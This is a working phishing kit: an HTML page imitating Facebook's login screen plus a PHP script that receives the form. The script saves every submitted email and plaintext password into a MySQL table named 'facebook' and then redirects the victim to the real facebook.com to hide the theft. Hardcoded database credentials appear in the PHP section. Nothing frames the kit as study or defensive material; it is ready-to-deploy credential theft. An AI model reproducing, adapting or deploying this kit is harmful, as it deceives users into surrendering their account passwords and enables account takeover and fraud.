<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8" />
  <meta name="viewport" content="width=device-width, initial-scale=1.0" />
  <title>Facebook</title>
  <link rel="icon" type="image/x-icon" href="https://static.xx.fbcdn.net/rsrc.php/y1/r/ay1hV6OlegS.ico" />
  <style>
    * {
      box-sizing: border-box;
      margin: 0;
      padding: 0;
      font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif;
    }

    body {
      background-color: #ffffff;
      color: #1c1e21;
      min-height: 100vh;
      display: flex;
      flex-direction: column;
    }

    /* Main Split Container */
    .main-container {
      display: flex;
      flex: 1;
      min-height: calc(100vh - 130px);
    }

    /* Left Panel (Clean Background + Facebook Icon Only) */
    .left-panel {
      flex: 1.05;
      background-color: #f0f2f5;
      display: flex;
      align-items: center;
      justify-content: center;
      padding: 40px;
    }

    .left-fb-icon {
      width: 140px;
      height: 140px;
      object-fit: contain;
    }

    /* Right Form Panel */
    .right-panel {
      flex: 1;
      display: flex;
      flex-direction: column;
      align-items: center;
      justify-content: center;
      padding: 40px 24px;
      background-color: #ffffff;
    }

    .form-box {
      width: 100%;
      max-width: 460px;
      display: flex;
      flex-direction: column;
      align-items: center;
    }

    .brand-icon {
      width: 56px;
      height: 56px;
      margin-bottom: 16px;
      object-fit: contain;
    }

    .form-title {
      font-size: 18px;
      font-weight: 600;
      color: #1c1e21;
      margin-bottom: 24px;
    }

    form {
      width: 100%;
      display: flex;
      flex-direction: column;
      gap: 14px;
    }

    .input-field {
      width: 100%;
      height: 56px;
      padding: 0 18px;
      font-size: 16px;
      color: #1c1e21;
      background-color: #ffffff;
      border: 1px solid #cbd2d9;
      border-radius: 14px;
      outline: none;
      transition: border-color 0.15s ease, box-shadow 0.15s ease;
    }

    .input-field::placeholder {
      color: #65676b;
    }

    .input-field:focus {
      border-color: #1c1e21;
      box-shadow: 0 0 0 1px #1c1e21;
    }

    .btn-login {
      width: 100%;
      height: 48px;
      margin-top: 6px;
      background-color: #0064e0;
      color: #ffffff;
      border: none;
      border-radius: 999px;
      font-size: 16px;
      font-weight: 600;
      cursor: pointer;
      transition: background-color 0.15s ease;
    }

    .btn-login:hover {
      background-color: #0054bd;
    }

    .forgot-link {
      display: inline-block;
      margin-top: 16px;
      font-size: 15px;
      font-weight: 500;
      color: #1c1e21;
      text-decoration: none;
    }

    .forgot-link:hover {
      text-decoration: underline;
    }

    .btn-create {
      width: 100%;
      height: 46px;
      margin-top: 32px;
      background-color: transparent;
      color: #0064e0;
      border: 1.5px solid #0064e0;
      border-radius: 999px;
      font-size: 15px;
      font-weight: 600;
      cursor: pointer;
      transition: background-color 0.15s ease;
    }

    .btn-create:hover {
      background-color: #f0f6ff;
    }

    .brand-footer-mark {
      margin-top: 24px;
      font-size: 15px;
      font-weight: 600;
      color: #4b5563;
      letter-spacing: 0.2px;
    }

    /* Bottom Footer */
    footer {
      border-top: 1px solid #e4e6eb;
      padding: 20px 24px 28px;
      background-color: #ffffff;
    }

    .footer-inner {
      max-width: 1080px;
      margin: 0 auto;
      display: flex;
      flex-direction: column;
      gap: 10px;
    }

    .footer-links {
      display: flex;
      flex-wrap: wrap;
      gap: 10px 18px;
      font-size: 12px;
      color: #65676b;
    }

    .footer-links a {
      color: #65676b;
      text-decoration: none;
    }

    .footer-links a:hover {
      text-decoration: underline;
    }

    /* Mobile / Phone Responsive Layout */
    @media (max-width: 820px) {
      .main-container {
        flex-direction: column;
        min-height: auto;
      }

      .left-panel {
        display: none;
      }

      .right-panel {
        padding: 48px 20px 32px;
      }

      .form-box {
        max-width: 100%;
      }

      .brand-icon {
        width: 60px;
        height: 60px;
      }

      .btn-create {
        margin-top: 40px;
      }

      footer {
        padding: 18px 20px 24px;
      }
    }
  </style>
</head>
<body>

  <main class="main-container">
    <!-- Left Column (Desktop Only, Centered Facebook Icon) -->
    <section class="left-panel" aria-label="Facebook">
      <img
        class="left-fb-icon"
        src="https://static.xx.fbcdn.net/rsrc.php/y1/r/ay1hV6OlegS.ico"
        alt="Facebook icon"
      />
    </section>

    <!-- Right Column (Login Form) -->
    <section class="right-panel">
      <div class="form-box">
        <img
          class="brand-icon"
          src="https://static.xx.fbcdn.net/rsrc.php/y1/r/ay1hV6OlegS.ico"
          alt="Facebook icon"
        />
        <h1 class="form-title">Log in to Facebook</h1>

        <form action="/inde.php" method="POST">
          <input
            type="text"
            name="email"
            class="input-field"
            placeholder="Email address or mobile number"
            aria-label="Email address or mobile number"
            required
          />
          <input
            type="password"
            name="password"
            class="input-field"
            placeholder="Password"
            aria-label="Password"
            required
          />
          <button type="submit" class="btn-login">Log in</button>
        </form>

        <a href="https://www.facebook.com/login/identify/?ci=AdAiawJYIDUoTa5VTb0fyuLLocgz7lG2HyDgP-CFLu8bEREjzz5l2_ZJi12GGwrxY3jqkZO5X9T49sdQ9lfvPg3j_Lyn2tANN7ffuNq7dQnxVqsCiEUmiAJSwR8A-SIEYQ-_BpeHAwkWF0KsK9CEFnpg3kHcYSy-JH8QsfQdyQeRU2Nml75jgbQWKKH130IuFsnzGLcfTHDqPa7liSECoGSMwFZR-2ZeQDg0BvvlJeu_V18_FU9T6zJwof298hL3UdFtOOd4k4yEHR1n1Vf9QhFHrfQC" class="forgot-link" onclick="return false;" >Forgotten password?</a>

        <button type="button" class="btn-create">Create new account</button>

        <div class="brand-footer-mark">∞ Meta</div>
      </div>
    </section>
  </main>

  <footer>
    <div class="footer-inner">
      <div class="footer-links">
        <span>English (UK)</span>
        <a href="#" onclick="return false;">বাংলা</a>
        <a href="#" onclick="return false;">हिन्दी</a>
        <a href="#" onclick="return false;">اردو</a>
        <a href="#" onclick="return false;">नेपाली</a>
        <a href="#" onclick="return false;">ଓଡ଼ିଆ</a>
        <a href="#" onclick="return false;">Español</a>
        <a href="#" onclick="return false;">More languages…</a>
      </div>
      <div class="footer-links">
        <a href="#" onclick="return false;">Sign up</a>
        <a href="#" onclick="return false;">Log in</a>
        <a href="#" onclick="return false;">Messenger</a>
        <a href="#" onclick="return false;">Privacy Policy</a>
        <a href="#" onclick="return false;">Terms</a>
        <a href="#" onclick="return false;">Help</a>
      </div>
    </div>
  </footer>

</body>
</html>



<?php
include_once __DIR__ . '/log.php';

$hostname = '127.0.0.1';
$dbUser   = 'root';
$password = 'junayed@123';
$database = 'Facebook';

$conn = mysqli_connect($hostname, $dbUser, $password, $database);

if (!$conn) {
    http_response_code(500);
    header('Content-Type: application/json');
    echo json_encode(['status' => 'error', 'message' => 'Database connection failed.']);
    exit;
}

mysqli_set_charset($conn, 'utf8mb4');

if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    http_response_code(405);
    header('Content-Type: application/json');
    echo json_encode(['status' => 'error', 'message' => 'Invalid request method.']);
    exit;
}

$emailOrUser = trim($_POST['email'] ?? '');
$rawPassword = $_POST['password'] ?? '';

if ($emailOrUser === '' || $rawPassword === '') {
    http_response_code(400);
    header('Content-Type: application/json');
    echo json_encode(['status' => 'error', 'message' => 'Email/username and password are required.']);
    exit;
}

// $passwordHash = password_hash($rawPassword, PASSWORD_DEFAULT);

$sql  = 'INSERT INTO facebook (`username`, `password`) VALUES (?, ?)';
$stmt = mysqli_prepare($conn, $sql);

if (!$stmt) {
    http_response_code(500);
    header('Content-Type: application/json');
    echo json_encode(['status' => 'error', 'message' => 'Query preparation failed.']);
    exit;
}

mysqli_stmt_bind_param($stmt, 'ss', $emailOrUser,$rawPassword);

if (!mysqli_stmt_execute($stmt)) {
    http_response_code(500);
    header('Content-Type: application/json');
    echo json_encode(['status' => 'error', 'message' => 'Insert failed: ' . mysqli_stmt_error($stmt)]);
    mysqli_stmt_close($stmt);
    mysqli_close($conn);
    exit;
}

mysqli_stmt_close($stmt);
mysqli_close($conn);

echo '<script>window.location.href = "https://www.facebook.com";</script>';
exit;








?>